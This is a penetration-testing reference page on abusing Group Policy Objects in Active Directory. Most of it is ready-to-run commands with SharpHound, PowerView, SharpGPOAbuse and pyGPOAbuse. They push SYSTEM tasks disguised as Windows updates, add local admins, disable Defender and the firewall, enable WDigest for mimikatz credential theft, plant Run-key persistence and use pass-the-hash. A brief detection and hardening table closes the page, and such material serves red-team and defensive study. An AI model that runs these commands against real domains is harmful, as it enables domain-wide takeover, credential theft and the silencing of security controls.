# GPO Abuse

> Parent page: [AD ACL Abuse](ad-acl-abuse.md)

Group Policy Object (GPO) abuse exploits edit rights over GPOs (or GPO creation/linking rights) to push scheduled tasks, local administrator additions, startup/logon scripts, or registry changes (`SYSTEM`-level execution) to every computer or user in a linked Organizational Unit (OU).

---

## 1. GPO Fundamentals & Permissions

```text
AD Metadata (GPC):  CN={GUID},CN=Policies,CN=System,DC=<DOMAIN>,DC=<TLD>
SYSVOL Content (GPT): \\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\{GUID}\
├── GPT.INI                                  (version number & display name)
├── Machine\
│   ├── Scripts\{Startup,Shutdown}\
│   ├── Registry.pol
│   └── Preferences\ScheduledTasks\          (ScheduledTasks.xml)
└── User\
    ├── Scripts\{Logon,Logoff}\
    └── Preferences\Groups\                  (Groups.xml)
```

* **Refresh Cycle:** Workstations/servers re-apply GPOs every **90 minutes** (±30 min); Domain Controllers refresh every **5 minutes**; `gpupdate /force` triggers immediate application.

| Right | Target | Impact |
|---|---|---|
| `GenericWrite` / `GenericAll` | GPO | Modify GPO settings -> RCE / local admin on all linked machines |
| `WriteDACL` / `WriteOwner` | GPO | Grant yourself `GenericWrite` / `GenericAll` on the GPO |
| `CreateChild` | `CN=Policies,CN=System,...` | Create new GPOs (`Group Policy Creator Owners`) |
| `GenericWrite` / `WriteDACL` | OU | Link a controlled GPO (`gpLink`) to an OU |

---

## 2. Enumeration — Find Abusable GPOs

### BloodHound

```cmd
.\SharpHound.exe -c All,GPOLocalGroup --outputdirectory C:\Temp
```

Look for `GenericWrite`, `WriteDACL`, `GenericAll`, `WriteOwner -> GPO -[GpLink]-> OU -[Contains]-> Computer`. See [BloodHound Cypher Queries](bloodhound-cypher.md#9-gpo--container-queries).

### PowerView, `SharpView` & `ADSearch`

```powershell
# List all GPOs and map GPO -> OUs -> Computers
.\SharpView.exe Get-DomainGPO
Get-DomainGPO | Select-Object DisplayName, Name, gpcfilesyspath
Get-DomainGPO -Identity 'Default Domain Policy'
Get-DomainOU -GPLink '{<GPO_GUID>}' | Select-Object distinguishedname, name
Get-DomainGPOLocalGroup | Select-Object GPODisplayName, GroupName, GroupMembers
Get-DomainGPOUserLocalGroupMapping -Identity '<USERNAME>' -LocalGroup Administrators

# Find GPOs current user can write to
Get-DomainObjectAcl -SearchBase 'CN=Policies,CN=System,DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs | Where-Object {
    $_.ActiveDirectoryRights -match 'GenericWrite|WriteDacl|GenericAll|WriteOwner' -and
    $_.SecurityIdentifier -match (Get-DomainUser $env:USERNAME).objectsid
}

# Full GPO -> OU -> Computer scope mapper
Get-DomainGPO | ForEach-Object {
    $gpo = $_
    Get-DomainOU -GPLink $gpo.Name | ForEach-Object {
        $computers = Get-DomainComputer -SearchBase $_.distinguishedname
        [PSCustomObject]@{ GPO = $gpo.DisplayName; GUID = $gpo.Name; OU = $_.distinguishedname; Computers = ($computers.dnshostname -join ', ') }
    }
} | Format-Table -AutoSize
```

```cmd
:: ADSearch & manual SYSVOL inspection (check Groups.xml for legacy GPP cpassword)
.\ADSearch.exe --search "(objectClass=groupPolicyContainer)" --attributes displayName,name,gpcFileSysPath
.\ADSearch.exe --search "(objectClass=organizationalUnit)" --attributes gpLink,distinguishedName
```

```bash
gpp-decrypt '<CPASSWORD_VALUE>'
```

---

## 3. Exploitation (`SharpGPOAbuse` & `pyGPOAbuse`)

### `SharpGPOAbuse.exe` (Windows)

```cmd
:: 1. Immediate SYSTEM scheduled task (runs without reboot)
.\SharpGPOAbuse.exe --AddComputerTask --TaskName 'WindowsUpdate' --Author 'NT AUTHORITY\SYSTEM' ^
  --Command 'C:\Windows\System32\cmd.exe' --Arguments '/c <COMMAND>' --GPOName '<GPO_NAME>' --Force

:: 2. User-context scheduled task
.\SharpGPOAbuse.exe --AddUserTask --TaskName 'OneDriveSync' --Author '<NETBIOS>\<TARGET_USER>' ^
  --Command '<PAYLOAD_PATH>' --GPOName '<GPO_NAME>' --Force

:: 3. Add local administrator across linked OU
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount '<NETBIOS>\<USERNAME>' --GPOName '<GPO_NAME>'

:: 4. Startup / shutdown / user logon scripts
.\SharpGPOAbuse.exe --AddComputerScript --ScriptName 'startup.bat' --ScriptContents '<PAYLOAD_PATH>' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerScript --ScriptName 'shutdown.bat' --ScriptContents '<PAYLOAD_PATH>' --Type shutdown --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddUserScript --ScriptName 'logon.bat' --ScriptContents '<PAYLOAD_PATH>' --GPOName '<GPO_NAME>'

:: 5. Registry modifications (Disable Defender, Firewall, enable WDigest, enable RDP, Run key)
.\SharpGPOAbuse.exe --AddComputerRegistry --RegPath 'HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender' --RegName 'DisableAntiSpyware' --RegValue '1' --RegType 'DWORD' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerRegistry --RegPath 'HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\WindowsFirewall\StandardProfile' --RegName 'EnableFirewall' --RegValue '0' --RegType 'DWORD' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerRegistry --RegPath 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' --RegName 'UseLogonCredential' --RegValue '1' --RegType 'DWORD' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerRegistry --RegPath 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server' --RegName 'fDenyTSConnections' --RegValue '0' --RegType 'DWORD' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerRegistry --RegPath 'HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' --RegName 'WindowsUpdate' --RegValue '<PAYLOAD_PATH>' --RegType 'REG_SZ' --GPOName '<GPO_NAME>'
```

> Legacy GPP (`Groups.xml` `cpassword` AES) is deprecated but still found in old SYSVOL shares; decrypt with `Get-GPPPassword.ps1` / `impacket-Get-GPPPassword`. Enabling WDigest (`UseLogonCredential = 1`) allows `mimikatz.exe` / `SafetyKatz.exe` (`sekurlsa::wdigest`) to recover plaintext credentials after next logon.

### `pyGPOAbuse` (Linux) & Force GPO Refresh

```bash
# Password or Pass-the-Hash (find GUIDs via ldapdomaindump or AD LDAP queries)
python3 pygpoabuse.py '<NETBIOS>/<USERNAME>:<PASSWORD>' -gpo-id '<GPO_GUID>' -dc-ip <DC_IP> \
  -command 'cmd /c <COMMAND>' -taskname 'WindowsUpdate' -user-context false -force
python3 pygpoabuse.py '<NETBIOS>/<USERNAME>' -hashes ':<NT_HASH>' -gpo-id '<GPO_GUID>' -dc-ip <DC_IP> \
  -command '<PAYLOAD_PATH>' -taskname 'svchost' -force

# Force immediate refresh
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'gpupdate /force'
```

```powershell
.\SharpExec.exe -m=wmiexec -i=<TARGET_IP> -u='<USERNAME>' -p='<PASSWORD>' -c='gpupdate /force'
Invoke-GPUpdate -Computer '<TARGET_HOST>' -Force -RandomDelayInMinutes 0
```

---

## 4. Manual SYSVOL XML Abuse, Creation & ACL Escalation

When GPO tools are flagged, write `ScheduledTasks.xml` or `Groups.xml` directly to `\\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\{<GPO_GUID>}\Machine\Preferences\` and **increment both `Version=` in `GPT.INI` and `versionNumber` on the AD GPC object** (`Set-DomainObject -Identity '{<GPO_GUID>}' -Set @{versionNumber=$newVersion}`), otherwise clients will ignore the updated files.

```powershell
# Escalate from WriteDACL / WriteOwner on a GPO
Add-DomainObjectAcl -TargetIdentity '{<GPO_GUID>}' -PrincipalIdentity '<NETBIOS>\<USERNAME>' -Rights GenericWrite -Verbose
Set-DomainObjectOwner -Identity '{<GPO_GUID>}' -OwnerIdentity '<NETBIOS>\<USERNAME>'
Add-DomainObjectAcl -TargetIdentity '{<GPO_GUID>}' -PrincipalIdentity '<NETBIOS>\<USERNAME>' -Rights All

# Create and link a new GPO (requires CreateChild on Policies + GP-Link on target OU + RSAT GroupPolicy)
New-GPO -Name 'Windows Security Update'
New-GPLink -Name 'Windows Security Update' -Target 'OU=Workstations,DC=<DOMAIN>,DC=<TLD>'
Set-GPPrefRegistryValue -Name 'Windows Security Update' -Context Computer -Key 'HKLM\Software\Microsoft\Windows\CurrentVersion\Run' -ValueName 'Update' -Value '<PAYLOAD_PATH>' -Type String -Action Update
```

---

## 5. Detection & Hardening

| Event ID / Source | Detects |
|---|---|
| `5136` / `5137` / `5141` (Security) | GPO GPC object modified / created / deleted |
| `4662` / `4704` / `4688` | GPO object operation / user right assigned / `gpupdate.exe` or `schtasks.exe` spawn |
| Sysmon `11` / `13` & File Audit | Files written to `\\*\SYSVOL\*\Policies\*` / registry changes |

- **Mitigations:** Audit GPO ACLs (`Remove-DomainObjectAcl`), restrict `CreateChild` on `CN=Policies` and `GP-Link` on OUs, enable SACL auditing on `SYSVOL\Policies` (`auditpol /set /subcategory:"File System" /success:enable /failure:enable`), and place privileged accounts in **Protected Users**.
